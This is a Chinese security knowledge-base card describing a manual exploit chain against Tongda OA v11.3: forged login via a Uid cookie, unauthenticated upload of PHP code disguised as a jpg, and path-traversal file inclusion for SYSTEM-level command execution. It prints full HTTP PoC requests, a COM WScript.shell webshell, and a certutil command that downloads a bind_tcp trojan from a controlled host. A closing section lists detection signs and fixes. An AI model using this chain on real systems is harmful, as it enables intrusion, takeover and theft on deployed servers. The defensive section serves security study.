---
id: web-php-file-inclusion-tongda-oa-113-uid-login-im-upload-gateway-lfi
title: 通达OA v11.3 手工利用链：删除 Cookie 加 Uid 走任意用户登录取会话，/ispirit/im/upload.php 未授权上传 PHP 内容 jpg，再经 /ispirit/interface/gateway.php 文件包含执行
type: scenario
domain: web
path: web/php/file-inclusion
technique: tongda-oa-uid-any-user-login-ispirit-upload-gateway-lfi
aliases:
- 通达OA 11.3 任意用户登录
- ispirit im upload 未授权上传
- ispirit interface gateway 文件包含
- 通达OA Uid Cookie
- 通达OA 手工 getshell 链
tags:
- php
- oa
- tongda
- auth-bypass
- file-upload
- file-inclusion
- lfi
- webshell
- rce
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-11-16'
updated: '2026-11-16'
affected_versions: 通达OA v11.3（文章利用环境）
verification:
  verified_by: verifier-V844
  verified_at: '2026-11-16T04:58:11+08:00'
  notes: 已对照原文与 51 张本地图核对：img34/35 的 Burp 请求确认 gateway 包含 json.url=/general/../../attach/im/2108/1113958933.jpg 且 cmd=certutil 下载执行；img37 会话为 NT AUTHORITY\SYSTEM；上传 POST 字段（UPLOAD_MODE=2/P=123/DEST_UID=1/ATTACHMENT filename=jpg）与原文一致。medium 判断成立：任意用户登录关键截图（34.1-34.4）为外部图床未随文保存，仅正文文字（删 Cookie、加 Uid、返回 PHPSESSID）可依，未给出 Uid 具体参数值/接口，无法独立复现登录段；上传+包含段证据完整。versions 按文章「通达OA v11.3 漏洞利用」填写。
---

## 一句话结论

通达OA v11.3 手工链分三步：在登录请求中删除原 Cookie 并加入 `Uid`，服务端返回管理员 `PHPSESSID`（任意用户登录）；向未授权的 `/ispirit/im/upload.php` 以 `UPLOAD_MODE=2` 提交内容为 PHP 代码、文件名为 `jpg` 的 `ATTACHMENT`，文件落到 `attach/im/<日期>/<id>.jpg`；最后向 `/ispirit/interface/gateway.php` 提交 `json={"url":"/general/../../attach/im/<日期>/<id>.jpg"}&cmd=whoami`，`url` 被包含执行，PHP 代码用 `COM('WScript.shell')` 执行 cmd，获得 SYSTEM 权限。

## 原理

- **任意用户登录（会话伪造）**：登录接口在收到携带 `Uid` 的请求时未校验请求者身份，直接为该 Uid 对应用户签发会话。操作者先在登录处抓包，删除原有 Cookie、在请求中加入 `Uid`，响应即返回可用的 `PHPSESSID`；随后用该会话访问 `/general/` 确认已是管理员身份。根因是会话签发接口把客户端提供的用户标识当成了已认证身份。
- **未授权文件上传**：`/ispirit/im/upload.php` 属于 IM 附件上传接口，未做登录校验（文章请求中仅带 `PHPSESSID=123` 这样的占位会话），也不校验上传内容。提交 `UPLOAD_MODE=2`、`P=123`、`DEST_UID=1` 与 `ATTACHMENT` 段（`filename="jpg"`、`Content-Type: image/jpeg`、正文为 PHP 代码）即可落盘；服务端按附件类型把文件存到 `attach/im/<年月>/<随机id>.jpg`，扩展名不是 php，但内容原样保留。
- **文件包含执行**：`/ispirit/interface/gateway.php` 处理 `json` 参数中的 `url` 字段时，将 `/general/../../attach/im/...` 这样的相对路径拼入包含流程；`../` 穿越把包含目标指向上一步上传的 jpg。PHP 包含文件时只解析 `<?php ... ?>` 段，前面的二进制/文本不影响执行；上传的 PHP 代码从 `$_POST['cmd']` 取命令，用 `new COM('WScript.shell')` 执行并 `ReadAll()` 回显（Windows 环境）。
- **为什么整链成立**：三个缺陷各司其职——任意用户登录提供管理员会话（证明登录绕过并访问后台面），未授权上传提供「内容可控、路径可预测」的文件，gateway 的路径穿越包含提供执行入口。文章环境通达OA 以高权限运行，`whoami` 直接为 `nt authority\system`。
- **后续**：命令执行后用 `certutil -urlcache -split -f http://<第一层主机>/w7.exe c:/w7.exe` 下载 Windows bind_tcp 木马并执行上线，进入内网横向阶段。

## 触发条件

- 目标为通达OA v11.3（文章利用环境），Web 为 Windows + PHP，`COM` 组件可用（执行命令的 PHP 代码依赖 WScript.shell）。
- `/ispirit/im/upload.php` 与 `/ispirit/interface/gateway.php` 可从攻击者位置访问，且上传/包含接口未修复。
- 攻击者需要管理员会话时，登录接口仍接受携带 `Uid` 的伪造请求。
- 上传文件的落盘路径可预测或可从响应/目录规律推得（`attach/im/<年月>/<id>.jpg`）。

## 利用步骤

1. 抓登录包，删除原有 Cookie，在请求中加入 `Uid`（文章步骤：修改请求路径后加 `Uid`），提交后响应返回 `PHPSESSID`；用该会话访问 `/general/` 验证管理员身份。
2. 构造 `POST /ispirit/im/upload.php`，multipart 中依次放 `UPLOAD_MODE=2`、`P=123`、`DEST_UID=1`、`ATTACHMENT`（`filename="jpg"`、`Content-Type: image/jpeg`、正文为下面 PHP 代码），`Cookie: PHPSESSID=123` 占位即可。
3. 从响应或目录规律得到上传路径（文章为 `/general/../../attach/im/2108/1113958933.jpg` 这一形式）。
4. 发送 `POST /ispirit/interface/gateway.php`：`Content-Type: application/x-www-form-urlencoded`，body 为 `json={"url":"/general/../../attach/im/<日期>/<id>.jpg"}&cmd=whoami`。
5. 响应回显命令结果即 RCE；换成下载并执行木马：
   `certutil -urlcache -split -f http://<可控主机>/w7.exe c:/w7.exe`，再启动 bind_tcp 监听并运行木马。
6. 清理上传文件与会话，避免留痕（演练/授权环境）。

## PoC

上传（文章请求整理）：

```http
POST /ispirit/im/upload.php HTTP/1.1
Host: <target>:<port>
Content-Type: multipart/form-data; boundary=----WebKitFormBoundarypyfBh1YB4pV8McGB
Cookie: PHPSESSID=123

------WebKitFormBoundarypyfBh1YB4pV8McGB
Content-Disposition: form-data; name="UPLOAD_MODE"

2
------WebKitFormBoundarypyfBh1YB4pV8McGB
Content-Disposition: form-data; name="P"

123
------WebKitFormBoundarypyfBh1YB4pV8McGB
Content-Disposition: form-data; name="DEST_UID"

1
------WebKitFormBoundarypyfBh1YB4pV8McGB
Content-Disposition: form-data; name="ATTACHMENT"; filename="jpg"
Content-Type: image/jpeg

<?php
$command=$_POST['cmd'];
$wsh = new COM('WScript.shell');
$exec = $wsh->exec("cmd /c ".$command);
$stdout = $exec->StdOut();
$stroutput = $stdout->ReadAll();
echo $stroutput;
?>
------WebKitFormBoundarypyfBh1YB4pV8McGB--
```

包含执行：

```http
POST /ispirit/interface/gateway.php HTTP/1.1
Host: <target>:<port>
Content-Type: application/x-www-form-urlencoded
Content-Length: 69

json={"url":"/general/../../attach/im/图片路径"}&cmd=whoami
```

任意用户登录（文章文字描述，原始截图在外部图床未随文保存）：登录请求删除原 Cookie 后加入 `Uid`，响应返回的管理员 `PHPSESSID` 用于访问 `/general/`。

## 变体与关联

- 已有工具化组合链（任意用户登录 + 文件包含，未公开端点）见 [[web-php-file-inclusion-tongda-oa-any-user-login-lfi-getshell]]；本卡补全了手工端点、上传字段与 gateway 包含请求。
- 同产品其他链：[[web-php-rce-tongda-oa-api-ali-upload-work-php-json-eval-iconv]]（v11.8 上传 + work.php）、[[web-php-rce-tongda-oa-appbuilder-getdata-portal-eval]]、[[web-php-deserialization-tongda-oa-yii2-csrf-cookie-batchqueryresult-rce]]。
- 变体：上传内容可换成蚁剑/冰蝎一句话；命令执行代码可不用 COM，改用 `system`/`shell_exec`（若未被禁用）；包含路径可换 session 文件或日志文件等其它可控文件。
- 后利用：Windows 目标上常见下载执行 `certutil -urlcache -split -f`，再配合 bind_tcp/反向木马进入内网。

## 检测与防御

- 检测：登录接口出现带 `Uid` 且无原始 Cookie 的请求后，同一会话直接访问 `/general/`；`/ispirit/im/upload.php` 收到 `UPLOAD_MODE=2` 且附件内容含 `<?php`、`COM(`、`WScript.shell`；`gateway.php` 的 `json.url` 含 `../` 与 `attach/im/`；Web 目录出现 jpg 后缀但内容为 PHP 的文件；`certutil -urlcache` 下载可执行文件。
- 修复：升级通达OA 修复任意用户登录与文件包含；会话签发强制服务端身份校验并绑定来源；`im/upload.php` 加登录校验与内容/扩展名校验，上传目录禁止脚本解析；gateway 的 `url` 使用白名单映射，禁止 `..` 与跨目录；PHP 关闭不必要的 COM 组件，OA 以低权限账号运行。
